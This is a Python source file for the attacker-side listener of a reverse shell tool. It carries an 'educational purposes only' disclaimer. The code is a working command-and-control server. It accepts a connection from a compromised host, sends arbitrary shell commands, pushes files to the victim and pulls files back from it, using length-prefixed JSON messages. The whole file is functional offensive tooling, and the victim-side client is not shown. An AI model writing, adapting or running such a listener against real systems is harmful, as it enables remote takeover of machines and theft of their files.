#!/usr/bin/env python3
"""
Reverse Shell Listener (Attacker / Server side).

⚠️ FOR EDUCATIONAL PURPOSES ONLY — use only in authorized environments.
"""
from __future__ import annotations

import base64
import json
import logging
import os
import socket
import struct
import sys
from typing import Any

# Allow importing config.py from the project root
sys.path.insert(0, os.path.abspath(os.path.join(os.path.dirname(__file__), "..")))
import config  # noqa: E402

logging.basicConfig(
    level=getattr(logging, config.LOG_LEVEL, logging.INFO),
    format="[%(asctime)s] [%(levelname)s] %(message)s",
    datefmt="%H:%M:%S",
)
log = logging.getLogger("listener")


class Listener:
    """Simple command-and-control listener with length-prefixed JSON framing."""

    def __init__(self, host: str, port: int) -> None:
        self.host = host
        self.port = port
        self.connection: socket.socket | None = None

    # ------------------------------------------------------------------ #
    # Networking                                                         #
    # ------------------------------------------------------------------ #
    def start(self) -> None:
        server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        server.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        server.bind((self.host, self.port))
        server.listen(1)
        log.info("Listening on %s:%d ...", self.host, self.port)

        self.connection, address = server.accept()
        log.info("Connection established from %s", address)

    def _recv_exact(self, n: int) -> bytes:
        """Read exactly n bytes from the socket."""
        buf = b""
        while len(buf) < n:
            chunk = self.connection.recv(n - len(buf))
            if not chunk:
                raise ConnectionError("Connection closed by peer")
            buf += chunk
        return buf

    def safe_send(self, data: Any) -> None:
        """Send a JSON-serializable object with a 4-byte length prefix."""
        payload = json.dumps(data).encode(config.ENCODING)
        if len(payload) > config.MAX_PAYLOAD_SIZE:
            raise ValueError("Payload too large")
        header = struct.pack(">I", len(payload))
        self.connection.sendall(header + payload)
        log.debug("Sent %d bytes", len(payload))

    def safe_receive(self) -> Any:
        """Receive a length-prefixed JSON message."""
        header = self._recv_exact(4)
        (length,) = struct.unpack(">I", header)
        if length > config.MAX_PAYLOAD_SIZE:
            raise ValueError(f"Declared payload {length} exceeds limit")
        payload = self._recv_exact(length)
        log.debug("Received %d bytes", length)
        return json.loads(payload.decode(config.ENCODING))

    # ------------------------------------------------------------------ #
    # File transfer                                                      #
    # ------------------------------------------------------------------ #
    @staticmethod
    def read_file(path: str) -> str:
        """Read local file -> base64 string."""
        with open(path, "rb") as f:
            return base64.b64encode(f.read()).decode(config.ENCODING)

    @staticmethod
    def write_file(path: str, b64_content: str) -> str:
        """Write base64 string -> local file."""
        os.makedirs(os.path.dirname(path) or ".", exist_ok=True)
        with open(path, "wb") as f:
            f.write(base64.b64decode(b64_content))
        return f"[+] Saved to {path}"

    # ------------------------------------------------------------------ #
    # Main loop                                                          #
    # ------------------------------------------------------------------ #
    def run(self) -> None:
        try:
            while True:
                raw = input(">> ").strip()
                if not raw:
                    continue

                parts = raw.split()
                command = parts[0].lower()

                if command == "upload":
                    if len(parts) != 3:
                        print("Usage: upload <local_path> <remote_path>")
                        continue
                    try:
                        content = self.read_file(parts[1])
                        self.safe_send(["upload", parts[2], content])
                        print(self.safe_receive())
                    except FileNotFoundError:
                        print(f"[-] Local file not found: {parts[1]}")
                    continue

                if command == "exit":
                    self.safe_send(["exit"])
                    break

                self.safe_send(parts)
                result = self.safe_receive()

                if command == "download" and len(parts) == 2:
                    if isinstance(result, str) and result.startswith("[-]"):
                        print(result)
                    else:
                        print(self.write_file(parts[1], result))
                else:
                    print(result)

        except (KeyboardInterrupt, ConnectionError) as exc:
            log.info("Session ended: %s", exc)
        finally:
            if self.connection:
                try:
                    self.connection.close()
                except OSError:
                    pass


def main() -> None:
    listener = Listener(config.HOST, config.PORT)
    listener.start()
    listener.run()


if __name__ == "__main__":
    main()
